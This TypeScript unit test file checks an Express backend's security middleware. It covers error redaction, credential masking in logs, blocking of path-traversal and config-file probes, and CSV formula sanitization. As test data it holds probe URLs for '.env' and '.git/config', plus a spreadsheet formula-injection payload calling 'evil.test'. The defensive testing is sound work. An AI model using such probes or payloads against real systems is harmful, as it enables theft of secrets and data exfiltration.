import { afterEach, describe, expect, test } from 'bun:test';
import type { Request, Response } from 'express';
import { errorMiddleware } from '../../backend/src/middleware/error.middleware.js';
import { pathSanitizationMiddleware, redactLogData } from '../../backend/src/middleware/security.middleware.js';
import { getParam } from '../../backend/src/utils/auth-helper.js';
import {
  MAX_SPREADSHEET_FILE_BYTES,
  MAX_SPREADSHEET_ROWS,
  formatCsvContent,
  parseXlsxRows,
  sanitizeCsvCell,
} from '../../src/lib/spreadsheet.js';

interface MockResponseState {
  statusCode: number;
  body: Record<string, unknown> | null;
}

function createMockRes(): { res: Response; state: MockResponseState } {
  const state: MockResponseState = { statusCode: 200, body: null };
  const res = {
    status(code: number) {
      state.statusCode = code;
      return res;
    },
    json(payload: Record<string, unknown>) {
      state.body = payload;
      return res;
    },
  } as unknown as Response;
  return { res, state };
}

describe('Phase 1.5 Security & Operational Unit Checks', () => {
  const originalNodeEnv = process.env.NODE_ENV;

  afterEach(() => {
    process.env.NODE_ENV = originalNodeEnv;
  });

  test('errorMiddleware hides stack traces, internal messages, and error codes for 500s in production', () => {
    process.env.NODE_ENV = 'production';
    const req = {} as Request;
    const { res, state } = createMockRes();
    const internalErr = Object.assign(new Error('postgresql://user:secret@10.0.0.5/db crashed'), {
      status: 500,
      code: 'ECONNREFUSED',
    });

    const originalConsoleError = console.error;
    console.error = () => {};
    try {
      errorMiddleware(internalErr, req, res, () => {});
    } finally {
      console.error = originalConsoleError;
    }

    expect(state.statusCode).toBe(500);
    expect(state.body?.success).toBe(false);
    expect(state.body?.message).toBe('An unexpected internal error occurred.');
    expect(JSON.stringify(state.body)).not.toContain('secret');
    expect(JSON.stringify(state.body)).not.toContain('ECONNREFUSED');
    expect((state.body?.error as Record<string, unknown>)?.details).toBeUndefined();
  });

  test('errorMiddleware translates Prisma P2002 unique violations and P2025 missing records cleanly', () => {
    process.env.NODE_ENV = 'production';
    const req = {} as Request;

    const { res: resDup, state: stateDup } = createMockRes();
    const originalConsoleError = console.error;
    console.error = () => {};
    try {
      errorMiddleware({ code: 'P2002', meta: { target: ['email'] }, message: 'Unique' }, req, resDup, () => {});
      expect(stateDup.statusCode).toBe(400);
      expect(stateDup.body?.message).toBe('A user with this email already exists.');

      const { res: resNotFound, state: stateNotFound } = createMockRes();
      errorMiddleware({ code: 'P2025', message: 'Record missing' }, req, resNotFound, () => {});
      expect(stateNotFound.statusCode).toBe(404);
      expect(stateNotFound.body?.message).toBe('Requested record was not found.');
    } finally {
      console.error = originalConsoleError;
    }
  });

  test('redactLogData recursively masks credentials in nested payloads and arrays', () => {
    const sample = {
      email: 'alice@tpd.local',
      password: 'PlainPassword123',
      nested: {
        apiKey: 're_live_secret_value',
        resetToken: 'tok_abc',
        note: 'safe note',
      },
      headers: [{ authorization: 'Bearer jwt-secret' }, { cookie: 'sid=123' }],
    };

    const redacted = redactLogData(sample) as Record<string, unknown>;
    expect(redacted.email).toBe('alice@tpd.local');
    expect(redacted.password).toBe('[REDACTED]');
    expect((redacted.nested as Record<string, unknown>).apiKey).toBe('[REDACTED]');
    expect((redacted.nested as Record<string, unknown>).resetToken).toBe('[REDACTED]');
    expect((redacted.nested as Record<string, unknown>).note).toBe('safe note');
    expect((redacted.headers as Array<Record<string, unknown>>)[0].authorization).toBe('[REDACTED]');
    expect((redacted.headers as Array<Record<string, unknown>>)[1].cookie).toBe('[REDACTED]');
  });

  test('pathSanitizationMiddleware blocks path traversal and sensitive configuration file probes', () => {
    const blockedUrls = [
      '/api/../.env',
      '/files/%2e%2e/secret',
      '/.env.production',
      '/.git/config',
      '/backup.sql',
    ];

    for (const targetUrl of blockedUrls) {
      const req = { path: targetUrl, originalUrl: targetUrl, url: targetUrl } as Request;
      const { res, state } = createMockRes();
      let calledNext = false;
      pathSanitizationMiddleware(req, res, () => {
        calledNext = true;
      });
      expect(calledNext).toBe(false);
      expect([400, 403, 404]).toContain(state.statusCode);
    }
  });

  test('Express 5 route param helper normalizes string, string[], and missing values', () => {
    expect(getParam({ params: { id: 'abc-123' } } as unknown as Request, 'id')).toBe('abc-123');
    expect(getParam({ params: { id: ['first-id', 'second-id'] } } as unknown as Request, 'id')).toBe('first-id');
    expect(getParam({ params: {} } as unknown as Request, 'id')).toBe('');
  });

  test('spreadsheet limits reject legacy .xls binary files, oversized uploads, and CSV formula payloads', async () => {
    expect(MAX_SPREADSHEET_FILE_BYTES).toBe(10 * 1024 * 1024);
    expect(MAX_SPREADSHEET_ROWS).toBe(10_000);

    const legacyXls = new File(['dummy'], 'leads.xls', { type: 'application/vnd.ms-excel' });
    await expect(parseXlsxRows(legacyXls)).rejects.toThrow('Legacy .xls binary format is not supported');

    const hugeFile = {
      name: 'huge.xlsx',
      size: MAX_SPREADSHEET_FILE_BYTES + 1,
    } as File;
    await expect(parseXlsxRows(hugeFile)).rejects.toThrow('maximum allowed size');

    expect(sanitizeCsvCell('\r=WEBSERVICE("https://evil.test")')).toMatch(/^"'/);
    expect(formatCsvContent(['Col'], [['-SUM(1,2)']])).toContain('"\'-SUM(1,2)"');
  });
});
